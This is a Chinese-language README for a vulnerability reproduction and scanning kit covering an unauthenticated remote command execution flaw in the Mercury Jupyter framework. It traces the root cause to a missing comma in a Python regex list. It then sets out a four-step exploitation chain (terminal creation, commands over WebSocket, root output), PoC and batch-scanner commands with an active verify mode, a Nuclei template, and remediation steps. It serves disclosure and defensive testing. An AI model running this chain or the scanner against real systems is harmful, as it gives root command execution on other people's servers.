# CVE-2026-111057 漏洞复现与扫描

Mercury（mljar，Jupyter Notebook 发布框架）3.0.0 ~ 3.2.3 未认证远程命令执行。
CVSS 10.0 / CWE-185。修复版本：3.2.4。

## 根因

`mercury_app/block_handler.py` 的 `BLOCKED_PATTERNS` 中，`/lab` 正则末尾漏写逗号：

```python
BLOCKED_PATTERNS = [
    r"/lab(?!/(?:extensions/|api/settings(?:/|$)|api/translations(?:/|$)))(?:/.*)?"   # <- 缺逗号
    r"/api/terminals(?:/.*)?",   # 被隐式拼接进上一条，整条失效
    ...
]
```

Python 相邻字符串字面量隐式拼接，使 `/api/terminals` 不再被拦截。
匿名攻击者 `POST /api/terminals` 创建终端 → `WS /terminals/websocket/{name}` 发 `["stdin", cmd]`
即可以 Mercury 进程权限（官方 Docker 镜像为 root）执行任意命令。

利用链（4 步）：

| 步骤 | 请求 | 期望响应 |
|---|---|---|
| 1 探测 | `GET /api/terminals` | 漏洞版 `200`；修复版 `403` |
| 2 建终端 | `POST /api/terminals` (空 JSON) | `201`，返回 `{"name": "1"}` |
| 3 执行 | `WS /terminals/websocket/{name}` 发送 `["stdin","id\n"]` | `["stdout","uid=0(root)..."]` |
| 4 清理 | `DELETE /api/terminals/{name}` | `204` |

## 目录结构

```
lab/
  Dockerfile             # ARG MERCURY_VERSION 控制装漏洞版/修复版
  docker-compose.yml     # 8323=mercury 3.2.3(漏洞)  8324=mercury 3.2.4(修复对照)
poc/
  reproduce.py           # 单目标完整 RCE 复现 (探测->建终端->WS执行->清理)
scanner/
  cve_2026_111057_scan.py# 批量扫描: 默认 safe 轻量模式(无副作用), --verify 主动验证
nuclei/
  CVE-2026-111057.yaml   # Nuclei 轻量检测模板
```

## 真实环境验证（2026-11-18，联动 vul-verify，环境已于当日 15:50 清理释放）

已在靶机 **10.22.16.81** 部署 Mercury 3.2.3（18323，漏洞版）+ 3.2.4（18324，对照）完成复现与回归：

```
[-] http://10.22.16.81:18324  not-vulnerable  GET /api/terminals -> 403 (被拦截)
[+] http://10.22.16.81:18323  vulnerable      ... | verify: terminal=1 created; RCE confirmed: uid=0(root) gid=0
```

漏洞版主动验证拿到 `uid=0(root)`，修复版无误报。完整证据链（明文 pcap / 服务端日志 / 标记文件 / 截图）见
`E:\AI-应急响应\漏洞复现知识库\materials\2026-11-18-CVE-2026-111057-Mercury未认证终端API远程代码执行漏洞\`。

> 实测适配：Mercury v3 无 `run` 子命令（启动为 `mercury --ip --port --working-dir --allow-root`）；
> 新版 jupyter_server 创建终端返回 **200** 而非 201（scanner/poc 均已兼容）。

## 复现步骤

```bash
# 1. 起本地靶场
cd lab && docker compose up -d --build

# 2. 对漏洞版复现 (预期 uid=0(root))
pip install requests websocket-client
python ../poc/reproduce.py http://127.0.0.1:8323 --cmd "id; whoami"

# 3. 对修复版对照 (预期匿名 403, 判定不存在漏洞)
python ../poc/reproduce.py http://127.0.0.1:8324
```

## 扫描脚本

```bash
# 单目标 (safe, 只发 GET, 无副作用)
python scanner/cve_2026_111057_scan.py -u http://127.0.0.1:8323

# 批量 + 导出
python scanner/cve_2026_111057_scan.py -f targets.txt -t 20 -o result.json --csv result.csv

# 主动验证 (创建终端执行 id 后自动删除, 仅限授权目标)
python scanner/cve_2026_111057_scan.py -f targets.txt --verify

# 走 Burp 代理观察流量
python scanner/cve_2026_111057_scan.py -u http://127.0.0.1:8323 --proxy http://127.0.0.1:8080
```

判定逻辑：
- `GET /api/terminals` 匿名返回 **200** → `vulnerable`
- 返回 **401/403** → `not-vulnerable`
- 3xx / 其他 → `unknown`（可能有前置代理鉴权，需人工确认）
- `--verify` 下建终端 + WS `id` 输出含 `uid=` → `verified: true`

Nuclei：

```bash
nuclei -t nuclei/CVE-2026-111057.yaml -l targets.txt
```

## 修复建议

1. 升级 `pip install -U mercury>=3.2.4`
2. 临时缓解：防火墙/VPN/带鉴权的反向代理限制 Mercury 访问面；或手工在 `BLOCKED_PATTERNS` 补上逗号
3. 排查已暴露实例的终端历史与文件改动（假定失陷）

## 参考

- [mljar/mercury 修复 commit 8c467129](https://github.com/mljar/mercury/commit/8c467129037ee9df269d543ac217ffd33b97bf3f)
- [GHSA-f8c7-rwf9-fmgm](https://github.com/mljar/mercury/security/advisories/GHSA-f8c7-rwf9-fmgm)
- [NVD CVE-2026-111057](https://nvd.nist.gov/vuln/detail/CVE-2026-111057)
- [nuclei-templates PR #17884](https://github.com/projectdiscovery/nuclei-templates/pull/17884)
